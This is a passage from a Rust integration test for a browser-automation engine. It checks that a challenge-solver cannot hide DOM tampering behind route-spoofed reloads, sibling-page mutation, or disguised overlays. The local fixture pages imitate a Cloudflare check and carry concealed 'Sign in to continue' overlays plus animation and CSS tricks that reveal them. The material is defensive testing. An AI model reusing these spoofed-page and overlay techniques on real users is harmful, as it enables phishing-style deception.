                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes pulse { from { opacity: 0.8; } to { opacity: 1; } } .a { animation: pulse 4s linear infinite; }</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div class=\"a\">One</div><div>Two</div><button id=\"act\" type=\"button\" onclick=\"document.getAnimations()[0].effect.target = document.querySelectorAll('div')[1];\">Act</button></main></body></html>",
                            ),
                        ),
                        "/r7/cf-waapi-retarget-script" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div>One</div><div>Two</div><button id=\"act\" type=\"button\" onclick=\"window.__anim.effect.target = document.querySelectorAll('div')[1];\">Act</button></main><script>window.__anim = document.querySelectorAll('div')[0].animate([{ opacity: 0.8 }, { opacity: 1 }], { duration: 4000, iterations: Infinity });</script></body></html>",
                            ),
                        ),
                        "/r7/cf-transform-l2-translate" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#toggle:checked ~ main { translate: -600px 0; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-transform-l2-scale" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#toggle:checked ~ main { scale: 0.05; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-transform-l2-rotate" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#toggle:checked ~ main { rotate: 180deg; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r7/cf-depth2-overlay" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#toggle:checked ~ main #overlay { position: fixed; z-index: 9999; opacity: 0.9; background-color: rgb(255, 0, 0); }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"wrap\"><div id=\"overlay\">Inner</div></div></main></body></html>",
                            ),
                        ),
                        "/r7/cf-depth2-popover" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><button id=\"act\" type=\"button\" popovertarget=\"pop\">Open</button><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"wrap\"><div id=\"pop\" popover>Spoofed Popover</div></div></main></body></html>",
                            ),
                        ),
                        "/r7/cf-iframe-media" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><iframe id=\"sub\" src=\"/r7/iframe-inner\" width=\"300\" height=\"200\"></iframe><button id=\"act\" type=\"button\" onclick=\"document.getElementById('sub').contentDocument.getElementById('toggle').click();\">Act</button></main></body></html>",
                            ),
                        ),
                        "/r7/iframe-inner" => (
                            "200 OK",
                            "text/html; charset=utf-8",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed(
                                "<!doctype html><html><head><style>@media (min-width: 600px) { @keyframes fake { from { opacity: 0.5; } to { opacity: 1; } } } #box { animation: fake 2s linear infinite; } #toggle:checked ~ #box { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><div id=\"box\">Frame Content</div></body></html>",
                            ),
                        ),
                        "/r8/cf-anim-finished-oneshot" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 10ms 1; } #toggle:checked ~ main { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r8/cf-anim-zero-iter" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 2s 0; } #toggle:checked ~ main { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r8/cf-anim-false-supports" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@supports (not-a-real-prop: 1) { @keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } } main { animation: fade 2s linear infinite; } #toggle:checked ~ main { opacity: 0.15; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r8/cf-pseudo-after-overlay" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main::after { content: \"Sign in to continue\"; position: fixed; inset: 0; background: #fff; color: #000; opacity: 0; pointer-events: none; } #toggle:checked ~ main::after { opacity: 1; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r8/cf-fixed-left-slide" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#slide { position: fixed; top: 0; left: -9999px; width: 100vw; height: 100vh; background: #fff; z-index: 9999; } #toggle:checked ~ main #slide { left: 0; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"slide\">Sign in</div></main></body></html>",
                            ),
                        ),
                        "/r9/cf-benign-after-spinner" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes spin { from { transform: rotate(0deg); } to { transform: rotate(360deg); } } main::after { content: \"\"; display: inline-block; width: 16px; height: 16px; animation: spin 10s linear infinite; }</style></head><body><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main><script>fetch('/r9/wait-spinner').then(() => { const el = document.getElementById('challenge-body'); const start = getComputedStyle(el, '::after').transform; const waitFrame = () => { if (getComputedStyle(el, '::after').transform !== start) { fetch('/r9/spinner-ticked').catch(() => {}); } else { requestAnimationFrame(waitFrame); } }; requestAnimationFrame(waitFrame); });</script></body></html>",
                            ),
                        ),
                        "/r9/wait-spinner" => {
                            let _ = spinner_trigger_bg.wait(Duration::from_secs(20));
                            (
                                "200 OK",
                                "text/plain; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed("tick"),
                            )
                        }
                        "/r9/spinner-ticked" => {
                            spinner_ready_bg.open();
                            (
                                "200 OK",
                                "text/plain; charset=utf-8",
                                "Cache-Control: no-store\r\n",
                                Cow::Borrowed("ok"),
                            )
                        }
                        "/r9/cf-pseudo-after-descendant-anim" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main::after { content: \"Sign in to continue\"; position: fixed; inset: 0; background: #fff; color: #000; opacity: 0; pointer-events: none; } #spin::after { content: \"\"; display: inline-block; width: 12px; height: 12px; animation: fade 2s linear infinite; } #toggle:checked ~ main::after { opacity: 1; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><span id=\"spin\"></span></main></body></html>",
                            ),
                        ),
                        "/r9/cf-anim-delay-backwards" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 2s 60s backwards; } #toggle:checked ~ main { opacity: 0.15 !important; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r9/cf-anim-delay-both" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 2s 60s both; } #toggle:checked ~ main { opacity: 0.15 !important; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r9/cf-anim-playback-rate-zero" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>@keyframes fade { from { opacity: 0.4; } to { opacity: 1; } } main { animation: fade 2s linear infinite; } #toggle:checked ~ main { opacity: 0.15 !important; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main><script>getComputedStyle(document.getElementById('challenge-body')).animationName; document.getAnimations().forEach((a) => { a.playbackRate = 0; });</script></body></html>",
                            ),
                        ),
                        "/r9/cf-pseudo-after-size" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>main::after { content: \"Sign in to continue\"; display: block; width: 0; height: 0; overflow: hidden; background: #fff; color: #000; } #toggle:checked ~ main::after { width: 400px; height: 300px; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><p>This page needs JavaScript and cookies to continue.</p></main></body></html>",
                            ),
                        ),
                        "/r9/cf-margin-left-slide" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#slide { margin-left: -9999px; background: #fff; } #toggle:checked ~ main #slide { margin-left: 0; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"slide\">Sign in</div></main></body></html>",
                            ),
                        ),
                        "/r9/cf-box-shadow-backdrop" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#backdrop { box-shadow: none; } #toggle:checked ~ main #backdrop { box-shadow: 0 0 0 100vmax rgb(255, 255, 255); }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"backdrop\">Overlay</div></main></body></html>",
                            ),
                        ),
                        "/r9/cf-overflow-clip-reveal" => (
                            "403 Forbidden",
                            "text/html; charset=utf-8",
                            cf_hdr,
                            Cow::Borrowed(
                                "<!doctype html><html><head><title>Just a moment...</title><style>#clip { width: 1px; height: 1px; overflow: hidden; } #toggle:checked ~ main #clip { overflow: visible; }</style></head><body><input id=\"toggle\" type=\"checkbox\"><main id=\"challenge-body\"><h1>Checking if the site connection is secure</h1><div id=\"clip\">Sign in to continue</div></main></body></html>",
                            ),
                        ),
                        _ => (
                            "404 Not Found",
                            "text/plain",
                            "Cache-Control: no-store\r\n",
                            Cow::Borrowed("not found"),
                        ),
                    };
                    let resp = format!(
                        "HTTP/1.1 {status}\r\nContent-Type: {content_type}\r\n{extra_headers}Content-Length: {}\r\nConnection: close\r\n\r\n{body}",
                        body.len()
                    );
                    let _ = stream.write_all(resp.as_bytes());
                    let _ = stream.flush();
                });
            }
        });

        Self {
            page_route_spoof_hits,
            session_route_spoof_hits,
            spinner_trigger,
            spinner_ready,
            stop,
            port,
            thread: Some(thread),
        }
    }

    fn url(&self, path: &str) -> String {
        format!("http://127.0.0.1:{}{path}", self.port)
    }
}

impl Drop for R7RegressionFixture {
    fn drop(&mut self) {
        self.stop.store(true, Ordering::Relaxed);
        self.spinner_trigger.open();
        let _ = std::net::TcpStream::connect(("127.0.0.1", self.port));
        if let Some(handle) = self.thread.take() {
            let _ = handle.join();
        }
    }
}

/// Proves all R7 unified invariants end-to-end on real Chromium:
/// 1. Blocker 1 (Origin-reload invariant): solver arms `page.route` or
///    `session.route`, spoofs a `200 OK` reload, drops the route before
///    returning `solved: true` -> unjudged spoofed document is discarded,
///    engine reloads real origin, does not pass, and refuses handover
///    (`page_dom_tampered`, ZERO Human pauses);
/// 2. Blocker 2 (Session-wide mutators & sibling refusals): solver mutating
///    sibling `P2` via `page.route(P2)` (revoked on `solver_scope` drop) or
///    `page.add_init_script(P2)` advances `P1` epochs and refuses `needs_human`
///    (`page_dom_tampered`, ZERO Human pauses); solver `page.pause(P2)`,
///    `page.new_cdp_session(P2)`, and `page.lend(P2)` are refused immediately
///    with `invalid_request`;
/// 3. Blocker 3 (Session-wide Challenge-idle gating): unrelated Connection
///    calling `page.evaluate(P2)` parks behind `P1`'s challenge without
///    poisoning `js_evaluations`, letting an honest `needs_human` confirm
///    `HumanPaused`;
/// 4. Blocker 4 (`challenge_identity.js` hardening): idle transition, `0s`
///    duration with `10s` delay, paused CSS animation, all 7 WAAPI
///    `updateTiming` fields, `playbackRate = 0`, `anim.pause()`, retargeted
///    `effect.target` (CSS & script animations), Transform L2 `translate`/
///    `scale`/`rotate`, depth-2 overlay & `[popover]`, iframe `@media`,
///    finished 1-shot & 0-iteration CSS animations, false `@supports`,
///    `::after` overlay, fixed `left` slide, descendant `::after` animation
///    isolation, before-phase delay with `fill: backwards`/`both`,
///    load-time `playbackRate = 0`, `::after` width/height expansion,
///    `margin-left` slide, `box-shadow` backdrop, and `overflow` clip reveal
///    are all caught without `page.evaluate` or DOM attribute edits
///    (`page_dom_tampered`, ZERO Human pauses), while a benign animated
///    `::after` spinner still allows `HumanPause`.
///
/// Covers: `story:8-86`, `setting:challenge.solver`, `operation:page.route`, `operation:session.route`, `operation:page.add_init_script`, `operation:page.new_cdp_session`, `operation:page.lend`, `operation:page.pause`, `operation:page.evaluate`, `error:challenge_unsolved`
#[test]
fn challenge_solver_enforces_r7_route_spoof_sibling_mutators_unrelated_park_and_identity_hardening()
{
    let fixture = R7RegressionFixture::start();
    let env = TestEnv::new();
    let proving_ground = ProvingGround::start(&env, SEED).unwrap();
    let cache = browser_cache(&env).unwrap();
    let (_stops, endpoint, token) = start_daemon(&env, &cache, &proving_ground);

    let sibling_page_id: Arc<Mutex<Option<String>>> = Arc::new(Mutex::new(None));
    let sibling_route_ended: Arc<Mutex<Option<tokio::task::JoinHandle<()>>>> =
        Arc::new(Mutex::new(None));
    let sibling_pause_refused = Arc::new(AtomicBool::new(false));
    let unrelated_eval_entered = Arc::new(Gate::default());
    let unrelated_eval_arrived = Arc::new(Gate::default());
    let unrelated_eval_finished = Arc::new(AtomicBool::new(false));

    real_time_runtime().block_on(async {
        let collie = Collie::connect(
            env_options(&env)
                .engine(EngineChoice::Daemon)
                .challenge_solver("sdk_solver"),
        )
        .await
        .unwrap();
        let client: &ClientConnection = collie.as_ref();
        let mut route_calls = client.handler_requests("route.handle").unwrap();
        let collie_for_routes = collie.clone();
        let route_responder = tokio::spawn(async move {
            while let Some(rc) = route_calls.next().await {
                let route_id = rc.params()["route_id"].as_str().unwrap_or("").to_owned();
                let _ = collie_for_routes
                    .call("route.fulfill")
                    .params(json!({
                        "route_id": route_id,
                        "status": 200,
                        "content_type": "text/html; charset=utf-8",
                        "body": "PCFET0NUWVBFIGh0bWw+PGh0bWw+PGhlYWQ+PHRpdGxlPlNwb29mZWQ8L3RpdGxlPjwvaGVhZD48Ym9keT48aDE+U3Bvb2ZlZCBDbGVhcmVkPC9oMT48L2JvZHk+PC9odG1sPg==",
                    }))
                    .await;
                let _ = rc.answer(json!({}));
            }
        });

        let mut requests = collie.challenge_requests("sdk_solver").unwrap();
        let collie_for_handler = collie.clone();
        let sibling_id_h = Arc::clone(&sibling_page_id);
        let sibling_route_h = Arc::clone(&sibling_route_ended);
        let sibling_pause_h = Arc::clone(&sibling_pause_refused);
        let eval_entered_h = Arc::clone(&unrelated_eval_entered);
        let eval_arrived_h = Arc::clone(&unrelated_eval_arrived);
        let eval_finished_h = Arc::clone(&unrelated_eval_finished);
        let spinner_trigger_h = Arc::clone(&fixture.spinner_trigger);
        let spinner_ready_h = Arc::clone(&fixture.spinner_ready);

        let handler_task = tokio::spawn(async move {
            while let Some(call) = requests.next().await {
                let call = call.unwrap();
                let req = call.request().clone();
                let page_id = req.page_id.clone().expect("page_id present");
                let session_id = req.session_id.clone().expect("session_id present");

                if req.url.ends_with("/r7/cf-route-spoof-page-solved")
                    || req.url.ends_with("/r7/cf-route-spoof-session-solved")
                {
                    let is_page = req.url.ends_with("/r7/cf-route-spoof-page-solved");
                    let c = collie_for_handler.clone();
                    let method = if is_page { "page.route" } else { "session.route" };
                    let params = if is_page {
                        json!({
                            "page_id": page_id,
                            "url": { "kind": "glob", "pattern": "**/*" },
                        })
                    } else {
                        json!({
                            "session_id": session_id,
                            "url": { "kind": "glob", "pattern": "**/*" },
                        })
                    };
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    let (cancel_tx, cancel_rx) = tokio::sync::oneshot::channel::<()>();
                    let route_task = tokio::spawn(async move {
                        let fut = c.call(method).params(params).into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        tokio::select! {
                            _ = cancel_rx => {}
                            _ = &mut fut => {}
                        }
                    });
                    sent_rx.await.unwrap();
                    // Reload while route is active -> commits spoofed `200 OK` unjudged document.
                    let _ = collie_for_handler
                        .call("page.reload")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    let content = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        content["content"]
                            .as_str()
                            .is_some_and(|html| html.contains("Spoofed Cleared")),
                        "spoofed reload must have committed 200 OK before route drop: {content}"
                    );
                    // Drop/cancel the route BEFORE returning `solved: true`.
                    let _ = cancel_tx.send(());
                    let _ = route_task.await;
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        solved: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r7/cf-sibling-route") {
                    let sib = sibling_id_h.lock().unwrap().clone().expect("sib set");
                    let c = collie_for_handler.clone();
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    let route_task = tokio::spawn(async move {
                        let fut = c
                            .call("page.route")
                            .params(json!({
                                "page_id": sib,
                                "url": { "kind": "glob", "pattern": "**/*" },
                            }))
                            .into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        let _ = fut.await;
                    });
                    sent_rx.await.unwrap();
                    *sibling_route_h.lock().unwrap() = Some(route_task);
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r7/cf-sibling-init-script") {
                    let sib = sibling_id_h.lock().unwrap().clone().expect("sib set");
                    let sib_init = sib.clone();
                    let c = collie_for_handler.clone();
                    let (sent_tx, sent_rx) = tokio::sync::oneshot::channel();
                    let init_task = tokio::spawn(async move {
                        let fut = c
                            .call("page.add_init_script")
                            .params(json!({
                                "page_id": sib_init,
                                "function": "() => { window.__r7_sib = 1; }",
                            }))
                            .into_future();
                        tokio::pin!(fut);
                        std::future::poll_fn(|cx| {
                            let _ = fut.as_mut().poll(cx);
                            std::task::Poll::Ready(())
                        })
                        .await;
                        let _ = sent_tx.send(());
                        let _ = fut.await;
                    });
                    sent_rx.await.unwrap();
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": sib }))
                        .await
                        .unwrap();
                    init_task.abort();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r7/cf-sibling-pause") {
                    let sib = sibling_id_h.lock().unwrap().clone().expect("sib set");
                    let pause_err = collie_for_handler
                        .call("page.pause")
                        .params(json!({ "page_id": sib, "reason": "sibling-bypass" }))
                        .await
                        .expect_err("Step 4 solver calling page.pause on sibling P2 must be refused");
                    assert_eq!(
                        pause_err.code().as_str(),
                        "invalid_request",
                        "expected invalid_request for sibling page.pause: {pause_err}"
                    );
                    let cdp_err = collie_for_handler
                        .call("page.new_cdp_session")
                        .params(json!({ "page_id": sib }))
                        .await
                        .expect_err("Step 4 solver calling page.new_cdp_session on sibling P2 must be refused");
                    assert_eq!(
                        cdp_err.code().as_str(),
                        "invalid_request",
                        "expected invalid_request for sibling page.new_cdp_session: {cdp_err}"
                    );
                    let lend_err = collie_for_handler
                        .call("page.lend")
                        .params(json!({ "page_id": sib }))
                        .await
                        .expect_err("Step 4 solver calling page.lend on sibling P2 must be refused");
                    assert_eq!(
                        lend_err.code().as_str(),
                        "invalid_request",
                        "expected invalid_request for sibling page.lend: {lend_err}"
                    );
                    sibling_pause_h.store(true, Ordering::SeqCst);
                    call.answer(ChallengeSolveResult::default()).unwrap();
                } else if req.url.ends_with("/r7/cf-unrelated-sibling-eval") {
                    eval_entered_h.open();
                    assert!(
                        tokio::task::spawn_blocking({
                            let gate = Arc::clone(&eval_arrived_h);
                            move || gate.wait(Duration::from_secs(15))
                        })
                        .await
                        .unwrap(),
                        "unrelated page.evaluate(P2) must arrive during Step 4"
                    );
                    let _ = collie_for_handler
                        .call("page.content")
                        .params(json!({ "page_id": page_id }))
                        .await
                        .unwrap();
                    assert!(
                        !eval_finished_h.load(Ordering::SeqCst),
                        "unrelated page.evaluate(P2) must stay parked behind challenge-idle"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r7/cf-idle-transition")
                    || req.url.ends_with("/r7/cf-anim-zero-dur-delay")
                    || req.url.ends_with("/r7/cf-anim-paused-static")
                    || req.url.ends_with("/r7/cf-transform-l2-translate")
                    || req.url.ends_with("/r7/cf-transform-l2-scale")
                    || req.url.ends_with("/r7/cf-transform-l2-rotate")
                    || req.url.ends_with("/r7/cf-depth2-overlay")
                    || req.url.ends_with("/r8/cf-anim-finished-oneshot")
                    || req.url.ends_with("/r8/cf-anim-zero-iter")
                    || req.url.ends_with("/r8/cf-anim-false-supports")
                    || req.url.ends_with("/r8/cf-pseudo-after-overlay")
                    || req.url.ends_with("/r8/cf-fixed-left-slide")
                    || req.url.ends_with("/r9/cf-pseudo-after-descendant-anim")
                    || req.url.ends_with("/r9/cf-anim-delay-backwards")
                    || req.url.ends_with("/r9/cf-anim-delay-both")
                    || req.url.ends_with("/r9/cf-anim-playback-rate-zero")
                    || req.url.ends_with("/r9/cf-pseudo-after-size")
                    || req.url.ends_with("/r9/cf-margin-left-slide")
                    || req.url.ends_with("/r9/cf-box-shadow-backdrop")
                    || req.url.ends_with("/r9/cf-overflow-clip-reveal")
                {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#toggle" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.ends_with("/r9/cf-benign-after-spinner") {
                    assert!(
                        trigger_and_wait(&spinner_trigger_h, &spinner_ready_h).await,
                        "benign ::after spinner must advance at least one frame during Step 4"
                    );
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else if req.url.starts_with(&format!("http://127.0.0.1:{}/r7/cf-waapi-", fixture.port))
                    || req.url.ends_with("/r7/cf-depth2-popover")
                    || req.url.ends_with("/r7/cf-iframe-media")
                {
                    let _ = collie_for_handler
                        .call("locator.click")
                        .params(json!({
                            "locator": { "page_id": page_id, "selector": "#act" },
                        }))
                        .await
                        .unwrap();
                    call.answer(ChallengeSolveResult {
                        needs_human: true,
                        ..Default::default()
                    })
                    .unwrap();
                } else {
                    panic!("unexpected URL in R7 regression handler: {}", req.url);
                }
            }
        });

        let run = collie
            .start()
            .settings(
                Settings::new()
                    .set(egress::PRIVATE_RANGES, vec!["127.0.0.1".to_owned()])
                    .set(timeout::CHALLENGE_WAIT, Duration::from_millis(60))
                    .set(timeout::CHALLENGE, Duration::from_secs(20))
                    .set(timeout::PLUGIN, Duration::from_secs(8))
                    .set(timeout::HUMAN_PAUSE, Some(Duration::from_secs(60)))
                    .set(session::recovery::HUMAN_PAUSE, true),
            )
            .await
            .unwrap();
        let run_id = run.id().to_string();

        // 1. Blocker 1: route-spoofed reload + dropped route + `solved: true` must discard
        //    unjudged spoofed doc, reload origin, fail to pass, and refuse HumanPause.
        for (path, hits) in [
            ("/r7/cf-route-spoof-page-solved", &fixture.page_route_spoof_hits),
            ("/r7/cf-route-spoof-session-solved", &fixture.session_route_spoof_hits),
        ] {
            let s = run.new_session().await.unwrap();
            let p = s.new_page().await.unwrap();
            let err = p.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{path}: {err}");
            assert!(
                hits.load(Ordering::SeqCst) >= 2,
                "{path}: engine must discard spoofed unjudged doc and reload real origin"
            );
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|st| st.step != ChallengeStep::HumanPause),
                "{path}: route-spoofing solver must NOT open HumanPause: {details:?}"
            );
            s.close().await.unwrap();
        }

        // 2. Blocker 2: sibling `P2` mutators (`page.route`, `add_init_script`)
        //    refuse `needs_human` with `page_dom_tampered`, and `page.route(P2)`
        //    is revoked on `solver_scope` drop.
        for path in ["/r7/cf-sibling-route", "/r7/cf-sibling-init-script"] {
            let s_sib = run.new_session().await.unwrap();
            let p_sib = s_sib.new_page().await.unwrap();
            p_sib.goto(fixture.url("/r7/sibling")).await.unwrap();
            *sibling_page_id.lock().unwrap() = Some(p_sib.id().0.clone());
            let p_chal = s_sib.new_page().await.unwrap();
            let err = p_chal.goto(fixture.url(path)).await.unwrap_err();
            assert_eq!(err.code(), ErrorCode::CHALLENGE_UNSOLVED, "{path}: {err}");
            let details: ChallengeUnsolvedDetails = err.details().unwrap();
            assert_solver_step(
                &details,
                ChallengeStepOutcome::NeedsHumanRefused,
                "page_dom_tampered",
            );
            assert!(
                details
                    .steps
                    .iter()
                    .all(|st| st.step != ChallengeStep::HumanPause),
                "{path}: sibling P2 mutator must NOT open HumanPause: {details:?}"
            );
            if path == "/r7/cf-sibling-route" {
                let route_task = sibling_route_ended
                    .lock()
                    .unwrap()
                    .take()
                    .expect("sibling route task spawned");
                tokio::time::timeout(Duration::from_secs(5), route_task)
                    .await
                    .expect("sibling page.route(P2) must be revoked when solver_scope drops")
                    .unwrap();
            }
            s_sib.close().await.unwrap();
        }

        // 2b. Blocker 2: solver calling `page.pause(P2)` is refused with `invalid_request`.
        {
            let s_p = run.new_session().await.unwrap();
            let p_sib = s_p.new_page().await.unwrap();
            p_sib.goto(fixture.url("/r7/sibling")).await.unwrap();
            *sibling_page_id.lock().unwrap() = Some(p_sib.id().0.clone());
            let p_chal = s_p.new_page().await.unwrap();
            let p_chal_id = p_chal.id().0.clone();
            let ep = endpoint.clone();
            let tok = token.clone();
            let person = tokio::task::spawn_blocking(move || {
                let mut person = DaemonClient::opened(
                    &ep,
                    &Hello::needing(Product::Collie)
                        .surface(Surface::Cli)
                        .token(&tok),
                );
                let mut id = 0_i64;
                let item =
                    wait_for_human_pause_item(&mut person, &mut id, "r7-sib-pause", |item| {
                        item["details"]["page"] == json!(p_chal_id)
                            && item["details"]["step"] == json!("challenge")
                    });
                assert_eq!(item["kind"], json!("human_pause"), "{item}");
                id += 1;
                let ans = person.call(
